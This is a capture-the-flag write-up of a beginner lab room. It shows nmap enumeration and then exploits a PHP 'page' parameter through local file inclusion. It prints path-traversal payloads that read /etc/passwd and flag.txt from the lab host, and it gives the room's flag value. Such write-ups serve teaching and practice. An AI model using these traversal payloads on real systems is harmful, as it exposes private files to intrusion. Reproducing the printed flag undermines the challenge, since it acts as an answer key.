# Lo-Fi

## Room Information

The room description suggested being familiar with:

- LFI (Local File Inclusion)
- Path Traversal
- File Inclusion vulnerabilities

The room maker mentioned that file inclusion vulnerabilities happen when an application improperly treats user input as a path or reference to a server-side file. This can allow attackers to expose sensitive files, execute code, or compromise the web server.

With that in mind, I started with the usual enumeration.

---

## Initial Enumeration

### Nmap Scan

```bash
nmap -sV -sC -O -p- 10.49.157.73
```

Output:

```text
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.4
80/tcp open  http    Apache httpd 2.2.22 ((Ubuntu))
```

A few things stood out immediately:

- SSH was running on port 22.
- Apache was running on port 80.
- The website title was **Lo-Fi Music**.

So the obvious next step was to visit the website.

---

## Exploring the Website

The website looked pretty normal at first glance.

It contained YouTube recommendations for Lo-Fi music depending on your mood, such as:

- Relax
- Sleep
- Chill

Nothing looked suspicious initially.

While browsing around, I noticed something interesting in the URL:

```text
http://10.49.157.73/?page=relax.php
```

The application was using a `page` parameter to determine which PHP file should be loaded.

That immediately reminded me of Local File Inclusion vulnerabilities.

---

## Testing File Inclusion

To verify my suspicion, I tried changing the parameter value.

For example:

```text
http://10.49.157.73/?page=login.php
```

The application loaded a different page successfully.

This was a strong indication that user input was directly controlling which file the server included.

At this point, it looked like a potential LFI vulnerability.

---

## First Path Traversal Attempt

My first instinct was to try reading `/etc/passwd` directly:

```text
http://10.49.157.73/?page=/etc/passwd
```

Instead of showing the file, the application responded with:

```text
HACKKERRR!! HACKER DETECTED. STOP HACKING YOU STINKIN HACKER!
```

That was actually useful information.

It suggested that the application had some basic filtering in place, but the message also hinted that I was moving in the right direction.

---

## Bypassing the Filter

Since directly referencing `/etc/passwd` failed, I tried using directory traversal sequences.

First attempts with a small number of `../` sequences didn't work.

After experimenting a bit more and moving further up the directory tree, I eventually reached the filesystem root.

The successful payload was:

```text
http://10.49.157.73/?page=../../../etc/passwd
```

This time it worked.

Output:

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
...
www-data:x:33:33:www-data:/var/www:/bin/sh
...
```

Seeing the contents of `/etc/passwd` confirmed that the application was vulnerable to Local File Inclusion through path traversal.

---

## Looking for the Flag

Once I had confirmed the LFI vulnerability, I started thinking about what file to target next.

One of the most common things to try in beginner CTFs is:

```text
flag.txt
```

So I simply reused the same traversal path and pointed it at the flag file.

```text
http://10.49.157.73/?page=../../../flag.txt
```

And it worked immediately.

### Flag

```text
flag{e4478e0eab69bd642b8238765dcb7d18}
```

---

## Conclusion

This room was a straightforward introduction to:

- Local File Inclusion (LFI)
- Path Traversal
- Directory Traversal Sequences (`../`)
- Reading sensitive files such as `/etc/passwd`
- Identifying user-controlled file inclusion parameters

The biggest clue in this room was noticing that the `page` parameter directly controlled which file the application loaded. Once that was identified, the rest was simply experimenting with traversal sequences until the filesystem became accessible.
